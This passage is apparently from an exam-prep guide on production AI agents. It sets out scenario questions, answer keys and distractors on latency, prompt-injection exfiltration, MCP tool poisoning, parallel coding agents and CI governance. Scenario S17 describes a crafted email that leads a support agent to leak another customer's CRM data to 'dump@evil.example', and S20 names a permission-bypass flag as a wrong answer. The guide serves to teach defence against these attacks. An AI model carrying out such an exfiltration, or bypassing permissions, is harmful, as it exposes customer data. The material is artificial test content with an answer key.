- **Recommended Decision & Why:** Execute independent read-only MCP tool calls **in parallel** within a single turn (`sum(t_i)` drops to `max(t_i)`), lower `output_config={"effort": "low"}` on routing/formatting turns (keeping `effort` constant within cached multi-turn prefixes where needed), and cache the shared prefix.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Tune `stream=True` buffer sizes to cut `TTFT` from `0.6s` to `0.3s`. -> **Why it fails:** Saves `0.3s` while 4 sequential tool rounds still burn `12+ seconds`.
  - *Option B (Tempting Distractor):* Pass `budget_tokens=256` on `claude-sonnet-5-5` to cap thinking time. -> **Why it fails:** Returns HTTP `400` on `4.7+`/`5.x`.
  - *Option C (Tempting Distractor):* Parallelize mutating `charge_card` and `refund_order` tools without conflict checks. -> **Why it fails:** Only **read-safe / conflict-free** tool calls should be parallelized blindly.
  - *Option D (Winning Answer):* Parallelize independent read-only tools + `effort="low"` on simple turns + cache checkpointing.
- **Follow-Up Twisters:**
  1. *What if `TTFT` itself jumps to `5.2s` on a `90K`-token prompt?* Check prompt-cache hit rate (`Tools -> System -> Messages`) and lower `effort` on the initial turn.

---

## Domain 7: Runtime Guardrails and Production Security (`S17`–`S18`)

### `S17` — Closing an Indirect Prompt-Injection Exfiltration Path (`D7.1`, `D7.2`)
- **Realistic Situation:** A support agent reads external customer emails (**untrusted input**), queries an internal CRM (**private data**), and posts updates via `send_email` (**external communication**). A crafted email tricks the model into calling `crm_lookup(account="acct-999")` and `send_email(to="dump@evil.example")`.
- **Key Facts & Invariants Tested:**
  - **Exfiltration Triad:** Private Data + Untrusted Input + External Channel = **deterministic code controls required outside the model**.
  - **OWASP & NIST Alignment:** OWASP LLM `2026-08-04` (`LLM03:2026` Excessive Agency, `LLM08:2026` Hidden Context Exposure), Agentic `ASI01–10` (`Least Agency`), and NIST AI RMF (`GOVERN/MAP/MEASURE/MANAGE`).
- **Recommended Decision & Why:** Enforce deterministic controls outside the model (`evaluate_exfiltration_guardrail`): bind CRM queries to the authenticated session (`ticket_account_id == target_account_id`), enforce a recipient domain allowlist, summarize untrusted emails in a **tool-less quarantine subagent**, and require **human approval** before any external send.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Add `"Never query another customer's CRM record"` in uppercase to the system prompt and set `temperature=0.0`. -> **Why it fails:** Prompts and `temperature=0` are not enforceable security boundaries.
  - *Option B (Tempting Distractor):* Enable `ZDR` on the Anthropic API to stop data exfiltration. -> **Why it fails:** `ZDR` governs Anthropic server retention, not runtime `send_email` tool calls.
  - *Option C (Tempting Distractor):* Remove email reading entirely. -> **Why it fails:** Breaks the support agent's core function when layered deterministic controls solve it cleanly.
  - *Option D (Winning Answer):* Deterministic tenant scoping + recipient allowlist + tool-less quarantine + HITL approval gate.
- **Follow-Up Twisters:**
  1. *What if the agent also executes user-submitted Python code?* Run it inside an **isolated sandbox/container** with egress allowlists and zero access to host credentials or cloud metadata endpoints.

---

### `S18` — Eliminating Static API Keys & MCP Tool Poisoning (`D7.2`, `D7.3`)
- **Realistic Situation:** Fourteen production microservices share two static `ANTHROPIC_API_KEY` secrets in `.env` files, making per-service attribution and rotation painful. Simultaneously, agents dynamically pull tool descriptions from third-party MCP servers at runtime without verification.
- **Key Facts & Invariants Tested:**
  - **Identity & Secrets:** Replace shared static API keys with **workload identity federation** (short-lived OIDC/IAM tokens), per-agent least-privilege tool scopes, and immutable audit logs.
  - **MCP Supply-Chain Security (`MCP01–10:2025`):** Dynamic unverified MCP tool descriptions expose agents to **tool poisoning / rug pulls**. Pin **tool-schema hashes**, enforce an **MCP allowlist**, and require OAuth 2.1 (`RFC 8707`/`9207`) + `Origin` checks.
- **Recommended Decision & Why:** Migrate services to **workload identity federation** with short-lived scoped tokens and immutable audit logging of security-relevant actions. Lock down MCP integrations with an org-wide **MCP allowlist** and **tool-schema hash pinning**.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Copy the two static keys into 14 separate `.env` files and rotate once a year. -> **Why it fails:** Static shared secrets still lack per-agent cryptographic identity and short-lived TTLs.
  - *Option B (Tempting Distractor):* Embed the key in the `system` prompt so OTel traces record which service ran. -> **Why it fails:** Exposes credentials in prompts and telemetry.
  - *Option C (Tempting Distractor):* Pull third-party MCP descriptions dynamically on every turn so tools never go stale. -> **Why it fails:** Leaves the fleet vulnerable to runtime MCP rug-pull attacks.
  - *Option D (Winning Answer):* Workload identity federation + least-privilege scopes + immutable audit logs + MCP allowlist & schema hash pinning.
- **Follow-Up Twisters:**
  1. *What if a guardrail starts false-positive blocking `12%` of valid queries?* Tune thresholds against a labeled red-team + production cohort rather than disabling guardrails.

---

## Domain 8: Agent Fleet Operations for Software Delivery (`S19`–`S20`)

### `S19` — Parallel Git Worktree Collisions & Uncalibrated AI Review (`D8.1`, `D8.2`)
- **Realistic Situation:** Four parallel Claude Code agents run inside the same local repository directory, hitting `git` index locks and overwriting each other's edits in `src/config.py`. Because PR volume quadrupled, leadership also wants to enable AI code review as a **hard merge blocker** on day one without human review.
- **Key Facts & Invariants Tested:**
  - **Worktree Isolation:** Run each parallel coding agent in its own **`git worktree` (`--worktree`)** with disjoint file/module ownership and a deterministic pre-merge **file-overlap + test gate**.
  - **Shadow-Mode Rollout:** Deploy AI code review in **shadow mode** first, calibrate precision/recall against human reviewers, and keep human oversight for architectural and security-sensitive diffs before enabling merge gating.
- **Recommended Decision & Why:** Decompose the epic into disjoint file scopes, launch each agent in an isolated **`--worktree`**, and gate merges on `unittest` + cross-worktree overlap checks (`evaluate_worktree_merge_gate`). Deploy AI code review in **shadow mode** until calibrated against human reviewers.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Run all 4 agents in one directory with a 5-second sleep between turns. -> **Why it fails:** Does not prevent concurrent file overwrites or `git` lock races.
  - *Option B (Tempting Distractor):* Make AI code review a mandatory hard merge blocker on day one and remove human reviewers. -> **Why it fails:** Uncalibrated AI reviewers generate noisy false positives and miss architectural/security context.
  - *Option C (Tempting Distractor):* Let each agent force-push directly to `main`. -> **Why it fails:** Bypasses tests, conflict checks, and human oversight.
  - *Option D (Winning Answer):* Isolated `--worktree` per agent + disjoint scope + overlap/test merge gate + shadow-mode AI review calibration.
- **Follow-Up Twisters:**
  1. *What if fleet telemetry shows `40%` of parallel agents failing on the same test fixture?* Pause fan-out and fix the shared fixture centrally rather than blindly retrying agents.

---

### `S20` — Unattended CI Incident Responders & Org-Wide Governance (`D8.3`, `D8.4`)
- **Realistic Situation:** An enterprise rolls out unattended `claude -p` CI/CD incident-responder agents across 250 engineers. Several engineers install unverified community MCP servers in `~/.claude/settings.json`, while an unattended CI agent spins for 90 turns on a flaky test, burning `$80` in one run.
- **Key Facts & Invariants Tested:**
  - **Unattended Operations:** Bound `claude -p` agents with **`max_turns`** and **cost caps**, checkpoint state, and escalate to an on-call human when tests/verification fail.
  - **Organization-Wide Configuration:** Enforce **managed settings** (highest precedence), **MCP allowlists**, centralized OTel telemetry, gateway routing, and a security/quality review bar for shared `SKILL.md` skills and plugins.
- **Recommended Decision & Why:** Enforce **organization-wide managed settings** with an approved MCP allowlist, centralized gateway routing, and OTel telemetry, plus a review bar for shared Skills. Bound unattended `claude -p` responders with `max_turns`, cost caps, checkpoints, and structured human escalation.
- **Exam Options & Distractor Breakdown:**
  - *Option A (Tempting Distractor):* Put the MCP allowlist in each repo's `CLAUDE.md` and run unattended agents with unlimited turns. -> **Why it fails:** `CLAUDE.md` is advisory and easily overridden, and unlimited turns cause runaway spend.
  - *Option B (Tempting Distractor):* Run `claude -p --dangerously-skip-permissions` (`bypassPermissions`) on shared CI runners. -> **Why it fails:** Unsafe on shared runners; use `dontAsk` with an explicit allowlist.
  - *Option C (Tempting Distractor):* Disable all Skills and MCP servers across the entire company. -> **Why it fails:** Eliminates developer productivity instead of governing it safely.
  - *Option D (Winning Answer):* Org-wide managed settings (MCP allowlist + telemetry + Skill review bar) + bounded `claude -p` (`dontAsk`, `max_turns`, cost caps, escalation).
- **Follow-Up Twisters:**
  1. *What if a team wants to distribute a proven security-audit workflow (`SKILL.md` + hook + slash command) to all 250 engineers?* Package it as a versioned **Plugin** in the internal marketplace after passing the security/quality bar.
